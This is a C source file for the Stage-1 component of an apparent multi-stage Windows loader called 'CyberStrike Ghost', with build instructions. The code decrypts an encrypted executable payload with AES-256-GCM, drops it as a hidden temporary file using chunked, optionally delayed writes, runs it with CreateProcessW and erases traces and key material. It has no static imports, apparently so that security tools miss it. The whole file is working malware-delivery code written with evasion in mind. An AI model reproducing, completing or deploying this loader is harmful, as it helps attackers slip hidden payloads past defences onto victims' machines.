/*
 * CyberStrike Ghost Stage-1 (freestanding x64 PE image, no imports/CRT).
 *
 * Stage-0 maps this PE image into RW memory, applies section protections
 * (RX/RW) and calls stage1_entry(api, req). Stage-1:
 *   1. AES-256-GCM decrypts the sealed Go Ghost core using the K2 key derived
 *      by Stage-0 (BCrypt function pointers come from api, so this image has
 *      zero static imports).
 *   2. validates the decrypted MZ/PE header, writes it to a hidden temporary
 *      file, launches it with CreateProcessW and removes it when possible.
 *   3. wipes decrypted plaintext and key material before returning.
 *
 * Compile as a freestanding shared PE:
 *   gcc -O2 -s -ffreestanding -fno-stack-protector -fno-asynchronous-unwind-tables \
 *       -fno-ident -fno-builtin -fno-tree-loop-distribute-patterns \
 *       -mno-stack-arg-probe -fPIC -shared -nostdlib -nodefaultlibs \
 *       -Wl,-e,stage1_entry -o stage1.dll stage1.c
 */
#include "../common/ghost_abi.h"

#define CS_MAX_CORE (192ULL << 20)

/* Drip Loading: Stage-1 writes the decrypted core to its staging file in
 * small chunks with an optional inter-chunk pause (build-time generated). */
#ifndef CS_GHOST_DRIP_DELAY_MS
#define CS_GHOST_DRIP_DELAY_MS 0u
#endif
#ifndef CS_GHOST_DRIP_CHUNK_BYTES
#define CS_GHOST_DRIP_CHUNK_BYTES (64u << 10)
#endif

static void cs_zero(volatile unsigned char *p, SIZE_T n) {
    while (n--) *p++ = 0;
}

static unsigned int cs_rd32(const unsigned char *p) {
    return (unsigned int)p[0] | ((unsigned int)p[1] << 8) | ((unsigned int)p[2] << 16) | ((unsigned int)p[3] << 24);
}

static int cs_pe_header_ok(const unsigned char *buf, ULONG len) {
    if (len < 0x40 || buf[0] != 'M' || buf[1] != 'Z') return 0;
    unsigned int pe = cs_rd32(buf + 0x3c);
    if (pe > len || len - pe < 0x18) return 0;
    if (buf[pe] != 'P' || buf[pe + 1] != 'E' || buf[pe + 2] != 0 || buf[pe + 3] != 0) return 0;
    return 1;
}

static int cs_gcm_decrypt(const ghost_stage1_api_t *api, const unsigned char *key,
                          const unsigned char *blob, uint64_t blob_len,
                          const unsigned char *aad, ULONG aad_len,
                          unsigned char **out, ULONG *out_len) {
    if (blob_len <= (uint64_t)CS_GHOST_NONCE_LEN + CS_GHOST_TAG_LEN) return 0;
    uint64_t ct64 = blob_len - CS_GHOST_NONCE_LEN - CS_GHOST_TAG_LEN;
    if (ct64 > 0x7fffffffu) return 0;
    ULONG ct_len = (ULONG)ct64;
    const unsigned char *nonce = blob;
    const unsigned char *tag = blob + CS_GHOST_NONCE_LEN;
    const unsigned char *ct = blob + CS_GHOST_NONCE_LEN + CS_GHOST_TAG_LEN;

    BCRYPT_ALG_HANDLE alg = NULL;
    BCRYPT_KEY_HANDLE hkey = NULL;
    int ok = 0;
    if (api->BCryptOpenAlgorithmProvider(&alg, BCRYPT_AES_ALGORITHM, NULL, 0) < 0) goto done;
    if (api->BCryptSetProperty(alg, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_GCM,
                               (ULONG)sizeof(BCRYPT_CHAIN_MODE_GCM), 0) < 0) goto done;
    if (api->BCryptGenerateSymmetricKey(alg, &hkey, NULL, 0, (PUCHAR)key, 32, 0) < 0) goto done;

    unsigned char *plain = (unsigned char *)api->VirtualAlloc(NULL, ct_len ? ct_len : 1,
                                                              MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!plain) goto done;
    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO info;
    cs_zero((volatile unsigned char *)&info, sizeof(info));
    info.cbSize = sizeof(info);
    info.dwInfoVersion = BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO_VERSION;
    info.pbNonce = (PUCHAR)nonce;
    info.cbNonce = CS_GHOST_NONCE_LEN;
    info.pbTag = (PUCHAR)tag;
    info.cbTag = CS_GHOST_TAG_LEN;
    info.pbAuthData = (PUCHAR)aad;
    info.cbAuthData = aad_len;
    ULONG got = 0;
    LONG st = api->BCryptDecrypt(hkey, (PUCHAR)ct, ct_len, &info, NULL, 0, plain, ct_len, &got, 0);
    if (st < 0 || got != ct_len) {
        cs_zero(plain, ct_len);
        api->VirtualFree(plain, 0, MEM_RELEASE);
        goto done;
    }
    *out = plain;
    *out_len = got;
    ok = 1;
done:
    if (hkey) api->BCryptDestroyKey(hkey);
    if (alg) api->BCryptCloseAlgorithmProvider(alg, 0);
    return ok;
}

static void cs_wide_zero(wchar_t *p, SIZE_T n) {
    while (n--) *p++ = 0;
}

static int cs_write_all(const ghost_stage1_api_t *api, HANDLE h, const unsigned char *buf, ULONG len) {
    ULONG off = 0;
    ULONG max_chunk = CS_GHOST_DRIP_CHUNK_BYTES;
    if (max_chunk == 0 || max_chunk > (16u << 20)) max_chunk = (16u << 20);
    while (off < len) {
        DWORD written = 0;
        DWORD chunk = len - off > max_chunk ? max_chunk : (len - off);
        if (!api->WriteFile(h, buf + off, chunk, &written, NULL) || written != chunk) return 0;
        off += written;
        if (off < len && CS_GHOST_DRIP_DELAY_MS > 0 && api->Sleep) {
            api->Sleep(CS_GHOST_DRIP_DELAY_MS);
        }
    }
    return 1;
}

__declspec(dllexport) int stage1_entry(const ghost_stage1_api_t *api, const ghost_stage1_request_t *req) {
    if (!api || !req || !req->core_blob || !req->core_key) return 1;
    if (req->core_len <= (uint64_t)CS_GHOST_NONCE_LEN + CS_GHOST_TAG_LEN || req->core_len > CS_MAX_CORE) return 1;

    unsigned char *plain = NULL;
    ULONG plain_len = 0;
    if (!cs_gcm_decrypt(api, req->core_key, req->core_blob, req->core_len,
                        (const unsigned char *)CS_GHOST_AAD_CORE,
                        (ULONG)(sizeof(CS_GHOST_AAD_CORE) - 1), &plain, &plain_len)) {
        return 2;
    }
    if (!cs_pe_header_ok(plain, plain_len)) {
        cs_zero(plain, plain_len);
        api->VirtualFree(plain, 0, MEM_RELEASE);
        return 3;
    }

    int rc = 4;
    wchar_t temp_dir[264];
    wchar_t file_path[264];
    wchar_t cmd[280];
    cs_wide_zero(temp_dir, 264);
    cs_wide_zero(file_path, 264);
    cs_wide_zero(cmd, 280);
    DWORD n = api->GetTempPathW(264, temp_dir);
    if (n == 0 || n >= 260) goto cleanup;
    if (!api->GetTempFileNameW(temp_dir, L"csg", 0, file_path)) goto cleanup;

    HANDLE h = api->CreateFileW(file_path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
                                FILE_ATTRIBUTE_TEMPORARY | FILE_ATTRIBUTE_HIDDEN, NULL);
    if (h == INVALID_HANDLE_VALUE) goto cleanup;
    int wrote = cs_write_all(api, h, plain, plain_len);
    if (wrote && api->FlushFileBuffers) api->FlushFileBuffers(h);
    api->CloseHandle(h);
    if (!wrote) {
        api->DeleteFileW(file_path);
        goto cleanup;
    }

    DWORD plen = 0;
    while (file_path[plen] && plen < 260) plen++;
    if (plen == 0 || plen >= 264) {
        api->DeleteFileW(file_path);
        goto cleanup;
    }
    cmd[0] = L'"';
    for (DWORD i = 0; i < plen; i++) cmd[1 + i] = file_path[i];
    cmd[1 + plen] = L'"';
    cmd[2 + plen] = 0;

    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    cs_zero((volatile unsigned char *)&si, sizeof(si));
    cs_zero((volatile unsigned char *)&pi, sizeof(pi));
    si.cb = sizeof(si);

    BOOL launched = api->CreateProcessW(NULL, cmd, NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi);
    if (launched) {
        api->CloseHandle(pi.hThread);
        api->CloseHandle(pi.hProcess);
        rc = 0;
        /* While the child image is mapped Windows refuses deletion; schedule
         * removal at next reboot as a best-effort fallback (no-op if the
         * delete already succeeded). */
        if (!api->DeleteFileW(file_path) && api->MoveFileExW) {
            api->MoveFileExW(file_path, NULL, MOVEFILE_DELAY_UNTIL_REBOOT);
        }
    } else {
        api->DeleteFileW(file_path);
    }

cleanup:
    cs_zero(plain, plain_len);
    api->VirtualFree(plain, 0, MEM_RELEASE);
    cs_zero((volatile unsigned char *)temp_dir, sizeof(temp_dir));
    cs_zero((volatile unsigned char *)file_path, sizeof(file_path));
    cs_zero((volatile unsigned char *)cmd, sizeof(cmd));
    return rc;
}
